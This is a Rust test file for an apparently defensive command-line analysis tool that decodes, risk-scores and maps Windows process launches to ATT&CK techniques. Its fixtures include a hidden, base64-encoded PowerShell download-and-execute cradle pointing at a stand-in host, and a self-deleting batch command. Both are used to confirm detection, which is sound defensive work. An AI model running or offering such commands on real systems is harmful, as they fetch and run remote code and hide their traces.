//! Cross-module scenarios with fully deterministic fixtures.

use whymycmd_core::{
    Confidence, EvidenceKind, LaunchKind, ProcEvent, TraitKind, Verdict, WindowVisibility,
};
use whymycmd_why::{
    enrich, AttackMap, AttributionEngine, EmptyIndex, ProcessRecord, ProcessTree, RiskScorer,
};

fn utf16_b64(text: &str) -> String {
    let bytes: Vec<u8> = text
        .encode_utf16()
        .flat_map(|unit| unit.to_le_bytes())
        .collect();
    let alphabet = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for triple in bytes.chunks(3) {
        let a = triple[0] as u32;
        let b = triple.get(1).copied().unwrap_or(0) as u32;
        let c = triple.get(2).copied().unwrap_or(0) as u32;
        let value = (a << 16) | (b << 8) | c;
        out.push(alphabet[((value >> 18) & 63) as usize] as char);
        out.push(alphabet[((value >> 12) & 63) as usize] as char);
        out.push(if triple.len() > 1 {
            alphabet[((value >> 6) & 63) as usize] as char
        } else {
            '='
        });
        out.push(if triple.len() > 2 {
            alphabet[(value & 63) as usize] as char
        } else {
            '='
        });
    }
    out
}

#[test]
fn hidden_encoded_launch_flows_from_command_line_to_attack_map() {
    let payload =
        utf16_b64("IEX (New-Object Net.WebClient).DownloadString('http://bad.test/a.ps1')");
    let line = format!(
        "cmd.exe /d /c \"powershell.exe -nop -w hidden -ExecutionPolicy Bypass -enc={payload}\""
    );
    let mut event = ProcEvent::builder(4242, "cmd.exe", 10_000)
        .parent_pid(8)
        .parent_image_name(Some("explorer.exe".to_string()))
        .command_line(Some(line))
        .source(EvidenceKind::Etw)
        .window(WindowVisibility::Hidden)
        .build();

    let techniques = enrich(&mut event, &EmptyIndex);

    let decoded = event.decoded.as_ref().unwrap();
    assert_eq!(decoded.from, EvidenceKind::Etw);
    assert!(decoded.traits.contains(&TraitKind::EncodedCommand));
    assert!(decoded.traits.contains(&TraitKind::Download));
    assert!(decoded
        .unwrapped
        .as_deref()
        .unwrap()
        .starts_with("powershell.exe"));
    assert!(decoded
        .script
        .as_deref()
        .unwrap()
        .contains("DownloadString"));

    assert!(event.risk.score >= 70);
    assert_eq!(event.risk.verdict, Verdict::Alert);
    assert_eq!(
        event.attribution.as_ref().unwrap().kind,
        LaunchKind::UserShell
    );
    assert_eq!(
        event.attribution.as_ref().unwrap().confidence,
        Confidence::High
    );

    let ids: Vec<&str> = techniques.iter().map(|item| item.id.as_str()).collect();
    assert!(ids.contains(&"T1027"));
    assert!(ids.contains(&"T1059.001"));
    assert!(ids.contains(&"T1105"));
    assert!(ids.contains(&"T1564.003"));
    assert_eq!(ids.iter().filter(|id| **id == "T1027").count(), 1);
}

#[test]
fn tree_and_risk_agree_on_a_pid_reuse_scenario() {
    let mut tree = ProcessTree::new();
    tree.seed([
        ProcessRecord::new(4, "system", 0),
        ProcessRecord::child(31, 4, "old.exe", 1_000).with_exit_time(5_000),
        ProcessRecord::child(9, 4, "taskeng.exe", 39_000),
        ProcessRecord::child(31, 9, "powershell.exe", 40_000),
        ProcessRecord::child(77, 31, "cmd.exe", 41_000),
    ]);

    let chain = tree.build_chain(77, 41_000, 24);
    assert_eq!(chain[0].image_name, "cmd.exe");
    assert_eq!(chain[1].image_name, "powershell.exe");
    assert_eq!(chain[2].image_name, "taskeng.exe");
    assert_eq!(chain[3].image_name, "system");
    assert_eq!(tree.live_descendants_at(31, 0), Vec::<u32>::new());
    // The earlier tenant is dead and the later one has not started yet.
    assert!(tree.resolve(31, 39_000).is_none());
    assert_eq!(
        tree.resolve(31, 41_000).unwrap().image_name,
        "powershell.exe"
    );

    let mut event = ProcEvent::builder(77, "cmd.exe", 41_000)
        .parent_pid(31)
        .parent_image_name(Some("powershell.exe".to_string()))
        .command_line(Some("cmd.exe /c del /f %~f0".to_string()))
        .build();
    event.decoded = Some(whymycmd_why::decode(&event.command_line.clone().unwrap()));
    let _ = AttackMap::new().map(&event);
    event.risk = RiskScorer.score(&event);
    assert!(event
        .risk
        .factors
        .iter()
        .any(|factor| factor.key == "selfDeleting"));
    assert_eq!(
        AttributionEngine::default()
            .attribute(&event, &EmptyIndex)
            .kind,
        LaunchKind::Terminal
    );
}
